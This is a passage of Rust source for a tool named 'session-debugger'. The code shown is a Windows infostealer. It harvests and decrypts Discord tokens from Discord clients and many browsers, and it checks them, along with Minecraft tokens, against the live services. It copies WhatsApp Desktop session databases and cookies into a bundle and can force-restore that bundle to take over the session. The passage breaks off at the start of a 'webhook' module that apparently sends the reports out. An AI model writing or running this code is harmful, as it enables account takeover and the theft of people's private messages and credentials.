					files_scanned.push(path_str);
				}
			}
		}

		DiscordReport {
			scanned_at: now_iso8601(),
			files_scanned,
			tokens,
		}
	}

	pub fn save(report: &DiscordReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &DiscordReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("discord-tokens.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	pub fn report_to_json(report: &DiscordReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set(
			"filesScanned",
			Value::Array(
				report
					.files_scanned
					.iter()
					.map(|s| Value::String(s.clone()))
					.collect(),
			),
		);
		let tokens = report
			.tokens
			.iter()
			.map(|t| {
				let mut m = Value::object();
				m.set("token", Value::String(t.token.clone()));
				m.set("source", Value::String(t.source.clone()));
				m.set("sourceFile", Value::String(t.source_file.clone()));
				m.set("kind", Value::String(t.kind.clone()));
				m.set(
					"userId",
					match &t.user_id {
						Some(u) => Value::String(u.clone()),
						None => Value::Null,
					},
				);
				m.set(
					"valid",
					match &t.valid {
						Some(b) => Value::Bool(*b),
						None => Value::Null,
					},
				);
				m
			})
			.collect();
		root.set("tokens", Value::Array(tokens));
		root
	}

	fn make_token(token: String, source: &str, source_file: &str, kind: &str) -> DiscordToken {
		let user_id = user_id_from_token(&token);
		DiscordToken {
			token,
			source: source.to_string(),
			source_file: source_file.to_string(),
			kind: kind.to_string(),
			user_id,
			valid: None,
		}
	}

	fn user_id_from_token(token: &str) -> Option<String> {
		let first = token.split('.').next()?;
		if first.is_empty() || first == "mfa" {
			return None;
		}
		let decoded = base64_decode(first.as_bytes())?;
		let text = String::from_utf8(decoded).ok()?;
		if !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit()) {
			Some(text)
		} else {
			None
		}
	}

	fn is_token_char(b: u8) -> bool {
		b.is_ascii_alphanumeric() || b == b'_' || b == b'-' || b == b'.'
	}

	fn is_base64_char(b: u8) -> bool {
		b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' || b == b'-' || b == b'_'
	}

	fn base64_decode(input: &[u8]) -> Option<Vec<u8>> {
		let mut out = Vec::with_capacity(input.len() * 3 / 4);
		let mut buf: u32 = 0;
		let mut bits: u32 = 0;
		for &b in input {
			let v = match b {
				b'A'..=b'Z' => b - b'A',
				b'a'..=b'z' => b - b'a' + 26,
				b'0'..=b'9' => b - b'0' + 52,
				b'+' | b'-' => 62,
				b'/' | b'_' => 63,
				b'=' => break,
				_ => return None,
			};
			buf = (buf << 6) | v as u32;
			bits += 6;
			if bits >= 8 {
				bits -= 8;
				out.push((buf >> bits) as u8);
			}
		}
		Some(out)
	}

	fn extract_tokens(bytes: &[u8]) -> Vec<String> {
		let mut out = Vec::new();
		let mut i = 0;
		while i < bytes.len() {
			if !is_token_char(bytes[i]) {
				i += 1;
				continue;
			}
			let start = i;
			while i < bytes.len() && is_token_char(bytes[i]) {
				i += 1;
			}
			scan_run(&bytes[start..i], &mut out);
		}
		out
	}

	fn scan_run(run: &[u8], out: &mut Vec<String>) {
		let mut pos = 0;
		while pos < run.len() {
			if let Some((tok, len)) = match_at(run, pos) {
				out.push(tok);
				pos += len;
			} else {
				pos += 1;
			}
		}
	}

	fn match_at(run: &[u8], pos: usize) -> Option<(String, usize)> {
		let rest = &run[pos..];
		if rest.starts_with(b"mfa.") {
			let n = rest[4..]
				.iter()
				.take_while(|b| is_token_char(**b) && **b != b'.')
				.count();
			if (80..=90).contains(&n) {
				let total = 4 + n;
				return Some((String::from_utf8_lossy(&rest[..total]).into_owned(), total));
			}
		}
		let p1 = rest
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(20..=40).contains(&p1) || rest.get(p1) != Some(&b'.') {
			return None;
		}
		let p2 = rest[p1 + 1..]
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(4..=10).contains(&p2) || rest.get(p1 + 1 + p2) != Some(&b'.') {
			return None;
		}
		let p3 = rest[p1 + 1 + p2 + 1..]
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(20..=70).contains(&p3) {
			return None;
		}
		if !first_part_is_user_id(&rest[..p1]) {
			return None;
		}
		let total = p1 + 1 + p2 + 1 + p3;
		Some((String::from_utf8_lossy(&rest[..total]).into_owned(), total))
	}

	fn first_part_is_user_id(part: &[u8]) -> bool {
		match base64_decode(part) {
			Some(decoded) => match String::from_utf8(decoded) {
				Ok(text) => !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit()),
				Err(_) => false,
			},
			None => false,
		}
	}

	fn extract_encrypted_tokens(bytes: &[u8], key: Option<&[u8; 32]>) -> Vec<String> {
		let mut out = Vec::new();
		let mut i = 0;
		while i + ENCRYPTED_PREFIX.len() <= bytes.len() {
			if &bytes[i..i + ENCRYPTED_PREFIX.len()] == ENCRYPTED_PREFIX {
				let start = i + ENCRYPTED_PREFIX.len();
				let mut end = start;
				while end < bytes.len() && is_base64_char(bytes[end]) {
					end += 1;
				}
				if end > start {
					let run = &bytes[start..end];
					let mut len = run.len() - (run.len() % 4);
					while len >= 4 {
						if let Some(blob) = base64_decode(&run[..len]) {
							let plain = if blob.len() > 3 + 12 + 16
								&& (blob.starts_with(b"v10") || blob.starts_with(b"v11"))
							{
								match key {
									Some(k) => {
										let nonce = &blob[3..15];
										let tag = &blob[blob.len() - 16..];
										let ct = &blob[15..blob.len() - 16];
										aes_gcm_decrypt(k, nonce, ct, tag)
									}
									None => None,
								}
							} else {
								dpapi_decrypt(&blob)
							};
							if let Some(plain) = plain {
								if let Ok(text) = String::from_utf8(plain) {
									let trimmed = text.trim().to_string();
									if !trimmed.is_empty() {
										out.push(trimmed);
										break;
									}
								}
							}
						}
						len -= 4;
					}
				}
				i = end.max(i + 1);
			} else {
				i += 1;
			}
		}
		out
	}

	fn extract_tokens_wide(bytes: &[u8]) -> Vec<String> {
		let mut narrow = Vec::with_capacity(bytes.len() / 2);
		let mut i = 0;
		while i + 1 < bytes.len() {
			if bytes[i + 1] == 0 {
				narrow.push(bytes[i]);
			} else {
				narrow.push(0);
			}
			i += 2;
		}
		extract_tokens(&narrow)
	}

	fn collect_files(path: &Path) -> Vec<PathBuf> {
		if path.is_file() {
			return vec![path.to_path_buf()];
		}
		let mut out = Vec::new();
		if let Ok(entries) = fs::read_dir(path) {
			for entry in entries.flatten() {
				let p = entry.path();
				if p.is_file() {
					let ext = p.extension().and_then(|e| e.to_str()).unwrap_or("");
					if ext == "ldb" || ext == "log" {
						out.push(p);
					}
				}
			}
		}
		out
	}

	fn sources() -> Vec<Source> {
		let mut out: Vec<Source> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		let app_data = env::var("APPDATA").ok();
		let local_app_data = env::var("LOCALAPPDATA").ok();

		if let Some(ref app_data) = app_data {
			let base = Path::new(app_data);
			for (name, dir) in [
				("Discord", "discord"),
				("Discord PTB", "discordptb"),
				("Discord Canary", "discordcanary"),
				("Discord Development", "discorddevelopment"),
				("Lightcord", "Lightcord"),
			] {
				add_source(
					&mut out,
					&mut seen,
					name,
					base.join(dir).join("Local Storage").join("leveldb"),
				);
			}
			add_source(
				&mut out,
				&mut seen,
				"Opera",
				base.join("Opera Software").join("Opera Stable").join("Local Storage").join("leveldb"),
			);
			add_source(
				&mut out,
				&mut seen,
				"Opera GX",
				base.join("Opera Software").join("Opera GX Stable").join("Local Storage").join("leveldb"),
			);

			let ff_root = base.join("Mozilla").join("Firefox").join("Profiles");
			if let Ok(entries) = fs::read_dir(&ff_root) {
				for entry in entries.flatten() {
					let p = entry.path();
					if p.is_dir() {
						add_source(
							&mut out,
							&mut seen,
							"Firefox",
							p.join("storage").join("default").join("https+++discord.com").join("ls").join("data.sqlite"),
						);
					}
				}
			}
		}

		if let Some(ref local) = local_app_data {
			let base = Path::new(local);
			for (name, parts) in [
				("Chrome", &["Google", "Chrome", "User Data"][..]),
				("Edge", &["Microsoft", "Edge", "User Data"][..]),
				("Brave", &["BraveSoftware", "Brave-Browser", "User Data"][..]),
				("Vivaldi", &["Vivaldi", "User Data"][..]),
				("Yandex", &["Yandex", "YandexBrowser", "User Data"][..]),
			] {
				let mut root = base.to_path_buf();
				for part in parts {
					root.push(part);
				}
				if let Ok(entries) = fs::read_dir(&root) {
					for entry in entries.flatten() {
						let p = entry.path();
						if !p.is_dir() {
							continue;
						}
						let name_str = p
							.file_name()
							.map(|n| n.to_string_lossy().into_owned())
							.unwrap_or_default();
						if name_str == "Default" || name_str.starts_with("Profile ") {
							add_source(&mut out, &mut seen, name, p.join("Local Storage").join("leveldb"));
						}
					}
				}
			}
		}

		out
	}

	fn add_source(out: &mut Vec<Source>, seen: &mut HashSet<String>, name: &'static str, path: PathBuf) {
		let key = path.to_string_lossy().into_owned();
		if seen.insert(key) {
			out.push(Source { name, path });
		}
	}
}

mod verify {
	use std::ffi::c_void;
	use std::ptr;

	const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
	const WINHTTP_FLAG_SECURE: u32 = 0x0080_0000;
	const WINHTTP_QUERY_STATUS_CODE: u32 = 19;
	const WINHTTP_QUERY_FLAG_NUMBER: u32 = 0x2000_0000;
	const INTERNET_DEFAULT_HTTPS_PORT: u16 = 443;

	const RESOLVE_TIMEOUT_MS: i32 = 5000;
	const CONNECT_TIMEOUT_MS: i32 = 5000;
	const SEND_TIMEOUT_MS: i32 = 5000;
	const RECEIVE_TIMEOUT_MS: i32 = 8000;

	#[link(name = "winhttp")]
	extern "system" {
		fn WinHttpOpen(
			pszAgent: *const u16,
			dwAccessType: u32,
			pszProxyName: *const u16,
			pszProxyBypass: *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSetTimeouts(
			hInternet: *mut c_void,
			nResolveTimeout: i32,
			nConnectTimeout: i32,
			nSendTimeout: i32,
			nReceiveTimeout: i32,
		) -> i32;
		fn WinHttpConnect(
			hSession: *mut c_void,
			pswzServerName: *const u16,
			nServerPort: u16,
			dwReserved: u32,
		) -> *mut c_void;
		fn WinHttpOpenRequest(
			hConnect: *mut c_void,
			pwszVerb: *const u16,
			pwszObjectName: *const u16,
			pwszVersion: *const u16,
			pwszReferrer: *const u16,
			ppwszAcceptTypes: *const *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSendRequest(
			hRequest: *mut c_void,
			lpszHeaders: *const u16,
			dwHeadersLength: u32,
			lpOptional: *const c_void,
			dwOptionalLength: u32,
			dwTotalLength: u32,
			dwContext: usize,
		) -> i32;
		fn WinHttpReceiveResponse(hRequest: *mut c_void, lpReserved: *mut c_void) -> i32;
		fn WinHttpQueryHeaders(
			hRequest: *mut c_void,
			dwInfoLevel: u32,
			pwszName: *const u16,
			lpBuffer: *mut c_void,
			lpdwBufferLength: *mut u32,
			lpdwIndex: *mut u32,
		) -> i32;
		fn WinHttpCloseHandle(hInternet: *mut c_void) -> i32;
	}

	fn wide(s: &str) -> Vec<u16> {
		s.encode_utf16().chain(std::iter::once(0)).collect()
	}

	fn http_get(host: &str, path: &str, auth_header: &str) -> Result<u16, String> {
		let agent = wide("session-debugger/1.0");
		let host_w = wide(host);
		let path_w = wide(path);
		let verb = wide("GET");
		let headers = wide(&format!(
			"User-Agent: session-debugger/1.0\r\n{}\r\n",
			auth_header
		));

		unsafe {
			let session = WinHttpOpen(
				agent.as_ptr(),
				WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
				ptr::null(),
				ptr::null(),
				0,
			);
			if session.is_null() {
				return Err("WinHttpOpen failed".into());
			}
			WinHttpSetTimeouts(
				session,
				RESOLVE_TIMEOUT_MS,
				CONNECT_TIMEOUT_MS,
				SEND_TIMEOUT_MS,
				RECEIVE_TIMEOUT_MS,
			);

			let connect = WinHttpConnect(session, host_w.as_ptr(), INTERNET_DEFAULT_HTTPS_PORT, 0);
			if connect.is_null() {
				WinHttpCloseHandle(session);
				return Err("WinHttpConnect failed".into());
			}

			let request = WinHttpOpenRequest(
				connect,
				verb.as_ptr(),
				path_w.as_ptr(),
				ptr::null(),
				ptr::null(),
				ptr::null(),
				WINHTTP_FLAG_SECURE,
			);
			if request.is_null() {
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpOpenRequest failed".into());
			}

			let ok = WinHttpSendRequest(
				request,
				headers.as_ptr(),
				u32::MAX,
				ptr::null(),
				0,
				0,
				0,
			);
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpSendRequest failed: {}", err));
			}

			let ok = WinHttpReceiveResponse(request, ptr::null_mut());
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpReceiveResponse failed: {}", err));
			}

			let mut status: u32 = 0;
			let mut len: u32 = std::mem::size_of::<u32>() as u32;
			let ok = WinHttpQueryHeaders(
				request,
				WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
				ptr::null(),
				&mut status as *mut u32 as *mut c_void,
				&mut len,
				ptr::null_mut(),
			);
			WinHttpCloseHandle(request);
			WinHttpCloseHandle(connect);
			WinHttpCloseHandle(session);
			if ok == 0 {
				return Err("WinHttpQueryHeaders failed".into());
			}
			Ok(status as u16)
		}
	}

	/// Discord: GET /api/v10/users/@me with the token in Authorization.
	/// 200 = valid, 401/403 = invalid, anything else = unknown.
	pub fn check_discord(token: &str) -> Option<bool> {
		match http_get("discord.com", "/api/v10/users/@me", &format!("Authorization: {}", token)) {
			Ok(200) => Some(true),
			Ok(401) | Ok(403) => Some(false),
			_ => None,
		}
	}

	/// Minecraft: GET /minecraft/profile with the access token as Bearer.
	/// 200 = valid, 401/403 = invalid, anything else = unknown.
	pub fn check_minecraft(access_token: &str) -> Option<bool> {
		match http_get(
			"api.minecraftservices.com",
			"/minecraft/profile",
			&format!("Authorization: Bearer {}", access_token),
		) {
			Ok(200) => Some(true),
			Ok(401) | Ok(403) => Some(false),
			_ => None,
		}
	}

	pub fn label(valid: &Option<bool>) -> &'static str {
		match valid {
			Some(true) => "VALID",
			Some(false) => "INVALID",
			None => "UNKNOWN",
		}
	}

	pub fn icon(valid: &Option<bool>) -> &'static str {
		match valid {
			Some(true) => "✅",
			Some(false) => "❌",
			None => "❓",
		}
	}
}

mod whatsapp {
	use std::env;
	use std::fs;
	use std::path::{Path, PathBuf};
	use std::process::Command;
	use std::thread;
	use std::time::Duration;

	use crate::discovery::{default_config_dir, now_iso8601};
	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 64 * 1024 * 1024;
	const MAX_BUNDLE_BYTES: u64 = 512 * 1024 * 1024;
	const PACKAGE_PREFIX: &str = "5319275A.WhatsAppDesktop_";
	const MAX_WALK_DEPTH: usize = 8;

	pub struct BundleFile {
		pub relative: String,
		pub size: u64,
		pub sha256: String,
	}

	pub struct WhatsAppReport {
		pub scanned_at: String,
		pub found: bool,
		pub source_root: Option<String>,
		pub package: Option<String>,
		pub version: Option<String>,
		pub jids: Vec<String>,
		pub bundle_dir: Option<String>,
		pub files: Vec<BundleFile>,
		pub total_bytes: u64,
	}

	pub struct RestoreReport {
		pub bundle: String,
		pub source_root: String,
		pub verified: usize,
		pub restored: usize,
		pub failed: usize,
		pub launched: bool,
	}

	pub fn capture() -> WhatsAppReport {
		let mut report = WhatsAppReport {
			scanned_at: now_iso8601(),
			found: false,
			source_root: None,
			package: None,
			version: None,
			jids: Vec::new(),
			bundle_dir: None,
			files: Vec::new(),
			total_bytes: 0,
		};

		let root = match find_root() {
			Some(r) => r,
			None => return report,
		};
		report.found = true;
		report.source_root = Some(root.to_string_lossy().into_owned());
		report.package = root.file_name().map(|n| n.to_string_lossy().into_owned());
		report.version = read_version(&root);

		let mut selected: Vec<(String, PathBuf)> = Vec::new();
		collect(&root, &root, 0, &mut selected);
		selected.sort_by(|a, b| a.0.cmp(&b.0));

		let mut jids: Vec<String> = Vec::new();
		for (rel, path) in &selected {
			let lower = rel.to_ascii_lowercase();
			if !lower.contains("nondb_settings") && !lower.contains("localstate\\session.db") {
				continue;
			}
			if let Some(bytes) = crate::discord::read_file_shared(path) {
				for jid in extract_jids(&bytes) {
					if !jids.contains(&jid) {
						jids.push(jid);
					}
				}
			}
		}
		report.jids = jids;

		let base = default_config_dir().join("session-debugger").join("whatsapp");
		let stamp = now_iso8601().replace([':', '-'], "");
		let bundle = base.join(format!("bundle-{}", stamp));
		let files_dir = bundle.join("files");
		if fs::create_dir_all(&files_dir).is_err() {
			return report;
		}

		let mut total: u64 = 0;
		for (rel, path) in &selected {
			let bytes = match crate::discord::read_file_shared(path) {
				Some(b) => b,
				None => continue,
			};
			if bytes.is_empty() || bytes.len() as u64 > MAX_FILE_BYTES {
				continue;
			}
			if total + bytes.len() as u64 > MAX_BUNDLE_BYTES {
				break;
			}
			let dest = files_dir.join(rel);
			if let Some(parent) = dest.parent() {
				if fs::create_dir_all(parent).is_err() {
					continue;
				}
			}
			if fs::write(&dest, &bytes).is_err() {
				continue;
			}
			total += bytes.len() as u64;
			report.files.push(BundleFile {
				relative: rel.clone(),
				size: bytes.len() as u64,
				sha256: sha256_hex(&bytes),
			});
		}
		report.total_bytes = total;
		report.bundle_dir = Some(bundle.to_string_lossy().into_owned());

		let manifest = report_to_json(&report);
		let _ = fs::write(bundle.join("manifest.json"), json::stringify(&manifest));
		report
	}

	pub fn save(report: &WhatsAppReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &WhatsAppReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("whatsapp.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	pub fn report_to_json(report: &WhatsAppReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set("found", Value::Bool(report.found));
		root.set("sourceRoot", opt_str(&report.source_root));
		root.set("package", opt_str(&report.package));
		root.set("version", opt_str(&report.version));
		root.set(
			"jids",
			Value::Array(report.jids.iter().map(|j| Value::String(j.clone())).collect()),
		);
		root.set("bundleDir", opt_str(&report.bundle_dir));
		root.set("totalBytes", Value::Number(report.total_bytes as f64));
		let files = report
			.files
			.iter()
			.map(|f| {
				let mut m = Value::object();
				m.set("path", Value::String(f.relative.clone()));
				m.set("size", Value::Number(f.size as f64));
				m.set("sha256", Value::String(f.sha256.clone()));
				m
			})
			.collect();
		root.set("files", Value::Array(files));
		root
	}

	fn opt_str(v: &Option<String>) -> Value {
		match v {
			Some(s) => Value::String(s.clone()),
			None => Value::Null,
		}
	}

	fn find_root() -> Option<PathBuf> {
		if let Ok(local) = env::var("LOCALAPPDATA") {
			let packages = Path::new(&local).join("Packages");
			if let Ok(entries) = fs::read_dir(&packages) {
				let mut candidates: Vec<PathBuf> = Vec::new();
				for entry in entries.flatten() {
					let name = entry.file_name().to_string_lossy().into_owned();
					if name.starts_with(PACKAGE_PREFIX) && entry.path().join("LocalState").is_dir() {
						candidates.push(entry.path());
					}
				}
				candidates.sort();
				if let Some(path) = candidates.pop() {
					return Some(path);
				}
			}
		}
		if let Ok(roaming) = env::var("APPDATA") {
			let classic = Path::new(&roaming).join("WhatsApp");
			if classic.is_dir() {
				return Some(classic);
			}
		}
		if let Ok(local) = env::var("LOCALAPPDATA") {
			let classic = Path::new(&local).join("WhatsApp");
			if classic.is_dir() {
				return Some(classic);
			}
		}
		None
	}

	fn read_version(root: &Path) -> Option<String> {
		let path = root.join("LocalState").join("version");
		let text = fs::read_to_string(path).ok()?;
		let trimmed = text.trim().to_string();
		if trimmed.is_empty() {
			None
		} else {
			Some(trimmed)
		}
	}

	fn collect(root: &Path, dir: &Path, depth: usize, out: &mut Vec<(String, PathBuf)>) {
		if depth > MAX_WALK_DEPTH {
			return;
		}
		let entries = match fs::read_dir(dir) {
			Ok(e) => e,
			Err(_) => return,
		};
		for entry in entries.flatten() {
			let path = entry.path();
			let name = entry.file_name().to_string_lossy().into_owned();
			if path.is_dir() {
				let lower = name.to_ascii_lowercase();
				if lower == "transfers"
					|| lower == "cache"
					|| lower == "code cache"
					|| lower == "gpucache"
					|| lower == "shadercache"
					|| lower == "dawncache"
					|| lower == "dawngraphitecache"
					|| lower == "dawngraphitewebgpucache"
					|| lower == "crashpad"
					|| lower == "blob_storage"
					|| lower == "logs"
					|| lower == "rotatedlogs"
				{
					continue;
				}
				collect(root, &path, depth + 1, out);
				continue;
			}
			let rel = match path.strip_prefix(root) {
				Ok(r) => r.to_string_lossy().into_owned(),
				Err(_) => continue,
			};
			if should_capture(&rel) {
				out.push((rel, path));
			}
		}
	}

	fn should_capture(rel: &str) -> bool {
		let lower = rel.to_ascii_lowercase().replace('/', "\\");
		if lower.contains("localstate\\session.db") {
			return true;
		}
		if lower.contains("localstate\\sessions\\") && !lower.contains("\\transfers\\") {
			return true;
		}
		if lower.contains("localstate\\nondb_settings") {
			return true;
		}
		if lower.ends_with("localstate\\version")
			|| lower.ends_with("localstate\\sadrecord.dat")
			|| lower.ends_with("localstate\\callexitrecord.dat")
		{
			return true;
		}
		if lower.contains("local storage\\leveldb\\") {
			return true;
		}
		if lower.contains("indexeddb\\https_web.whatsapp.com_0.indexeddb") {
			return true;
		}
		if lower.contains("network\\cookies") {
			return true;
		}
		if lower.ends_with("\\preferences")
			|| lower.ends_with("\\preferences.bak")
			|| lower.ends_with("\\secure preferences")
			|| lower.ends_with("\\local state")
		{
			return true;
		}
		if lower.contains("session storage\\") || lower.contains("webstorage\\") {
			return true;
		}
		false
	}

	fn extract_jids(bytes: &[u8]) -> Vec<String> {
		let mut out = Vec::new();
		let text = String::from_utf8_lossy(bytes);
		for suffix in ["@s.whatsapp.net", "@lid", "@c.us"] {
			let mut search = 0usize;
			while let Some(pos) = text[search..].find(suffix) {
				let at = search + pos;
				let mut start = at;
				let bytes_b = text.as_bytes();
				while start > 0 {
					let c = bytes_b[start - 1];
					if c.is_ascii_digit() || c == b':' {
						start -= 1;
					} else {
						break;
					}
				}
				let candidate = &text[start..at];
				let digits = candidate.split(':').next().unwrap_or("");
				if digits.len() >= 5 && digits.len() <= 16 && digits.bytes().all(|b| b.is_ascii_digit()) {
					let jid = format!("{}{}", candidate, suffix);
					if !out.contains(&jid) {
						out.push(jid);
					}
				}
				search = at + suffix.len();
			}
		}
		out
	}

	fn sha256_hex(bytes: &[u8]) -> String {
		use std::fmt::Write as _;
		let digest = sha256(bytes);
		let mut out = String::with_capacity(64);
		for b in digest {
			let _ = write!(out, "{:02x}", b);
		}
		out
	}

	fn sha256(data: &[u8]) -> [u8; 32] {
		const K: [u32; 64] = [
			0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
			0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
			0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
			0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
			0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
			0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
			0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
			0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
		];
		let mut h: [u32; 8] = [
			0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19,
		];
		let mut msg = data.to_vec();
		let bit_len = (data.len() as u64).wrapping_mul(8);
		msg.push(0x80);
		while msg.len() % 64 != 56 {
			msg.push(0);
		}
		msg.extend_from_slice(&bit_len.to_be_bytes());

		for chunk in msg.chunks(64) {
			let mut w = [0u32; 64];
			for i in 0..16 {
				w[i] = u32::from_be_bytes([
					chunk[i * 4],
					chunk[i * 4 + 1],
					chunk[i * 4 + 2],
					chunk[i * 4 + 3],
				]);
			}
			for i in 16..64 {
				let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
				let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
				w[i] = w[i - 16]
					.wrapping_add(s0)
					.wrapping_add(w[i - 7])
					.wrapping_add(s1);
			}
			let mut a = h[0];
			let mut b = h[1];
			let mut c = h[2];
			let mut d = h[3];
			let mut e = h[4];
			let mut f = h[5];
			let mut g = h[6];
			let mut hh = h[7];
			for i in 0..64 {
				let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
				let ch = (e & f) ^ ((!e) & g);
				let temp1 = hh
					.wrapping_add(s1)
					.wrapping_add(ch)
					.wrapping_add(K[i])
					.wrapping_add(w[i]);
				let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
				let maj = (a & b) ^ (a & c) ^ (b & c);
				let temp2 = s0.wrapping_add(maj);
				hh = g;
				g = f;
				f = e;
				e = d.wrapping_add(temp1);
				d = c;
				c = b;
				b = a;
				a = temp1.wrapping_add(temp2);
			}
			h[0] = h[0].wrapping_add(a);
			h[1] = h[1].wrapping_add(b);
			h[2] = h[2].wrapping_add(c);
			h[3] = h[3].wrapping_add(d);
			h[4] = h[4].wrapping_add(e);
			h[5] = h[5].wrapping_add(f);
			h[6] = h[6].wrapping_add(g);
			h[7] = h[7].wrapping_add(hh);
		}
		let mut out = [0u8; 32];
		for i in 0..8 {
			out[i * 4..i * 4 + 4].copy_from_slice(&h[i].to_be_bytes());
		}
		out
	}

	fn latest_bundle() -> Option<PathBuf> {
		let base = default_config_dir().join("session-debugger").join("whatsapp");
		let entries = fs::read_dir(&base).ok()?;
		let mut bundles: Vec<PathBuf> = entries
			.flatten()
			.map(|e| e.path())
			.filter(|p| p.is_dir() && p.join("manifest.json").is_file())
			.collect();
		bundles.sort();
		bundles.pop()
	}

	fn stop_app() {
		for image in ["WhatsApp.exe", "WhatsApp.Root.exe"] {
			let _ = Command::new("taskkill")
				.args(["/IM", image, "/F"])
				.stdout(std::process::Stdio::null())
				.stderr(std::process::Stdio::null())
				.status();
		}
		thread::sleep(Duration::from_millis(800));
	}

	fn launch_app(package: &str) -> bool {
		let target = format!("shell:AppsFolder\\{}!App", package);
		Command::new("explorer.exe")
			.arg(target)
			.stdout(std::process::Stdio::null())
			.stderr(std::process::Stdio::null())
			.spawn()
			.is_ok()
	}

	pub fn restore(target: Option<&str>) -> Result<RestoreReport, String> {
		let bundle = match target {
			Some(t) if !t.eq_ignore_ascii_case("whatsapp") && !t.is_empty() => PathBuf::from(t),
			_ => latest_bundle().ok_or_else(|| {
				"no WhatsApp bundle found; run the debugger while logged in first".to_string()
			})?,
		};
		let manifest_path = bundle.join("manifest.json");
		let text = fs::read_to_string(&manifest_path)
			.map_err(|e| format!("manifest {}: {}", manifest_path.display(), e))?;
		let root = json::parse(&text).map_err(|e| format!("manifest parse: {}", e))?;
		let source_root = match root.get("sourceRoot") {
			Some(Value::String(s)) => s.clone(),
			_ => return Err("manifest missing sourceRoot".into()),
		};
		let package = match root.get("package") {
			Some(Value::String(s)) => s.clone(),
			_ => Path::new(&source_root)
				.file_name()
				.map(|n| n.to_string_lossy().into_owned())
				.unwrap_or_default(),
		};
		let files = match root.get("files") {
			Some(Value::Array(items)) => items.clone(),
			_ => return Err("manifest missing files".into()),
		};

		stop_app();

		let mut verified = 0usize;
		let mut restored = 0usize;
		let mut failed = 0usize;
		for item in &files {
			let rel = match item.get("path") {
				Some(Value::String(s)) => s.clone(),
				_ => continue,
			};
			let expected = match item.get("sha256") {
				Some(Value::String(s)) => s.clone(),
				_ => String::new(),
			};
			let src = bundle.join("files").join(&rel);
			let bytes = match fs::read(&src) {
				Ok(b) => b,
				Err(_) => {
					failed += 1;
					continue;
				}
			};
			if !expected.is_empty() && sha256_hex(&bytes) == expected {
				verified += 1;
			}
			let dest = Path::new(&source_root).join(&rel);
			if let Some(parent) = dest.parent() {
				let _ = fs::create_dir_all(parent);
			}
			match fs::write(&dest, &bytes) {
				Ok(_) => restored += 1,
				Err(_) => failed += 1,
			}
		}

		let launched = launch_app(&package);
		Ok(RestoreReport {
			bundle: bundle.to_string_lossy().into_owned(),
			source_root,
			verified,
			restored,
			failed,
			launched,
		})
	}
}

mod webhook {
	use std::ffi::c_void;
	use std::ptr;
	use std::time::{SystemTime, UNIX_EPOCH};

	use crate::discovery::DiscoveryReport;
	use crate::discord::DiscordReport;
	use crate::json::{self, Value};

	const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
	const WINHTTP_FLAG_SECURE: u32 = 0x0080_0000;
	const WINHTTP_QUERY_STATUS_CODE: u32 = 19;
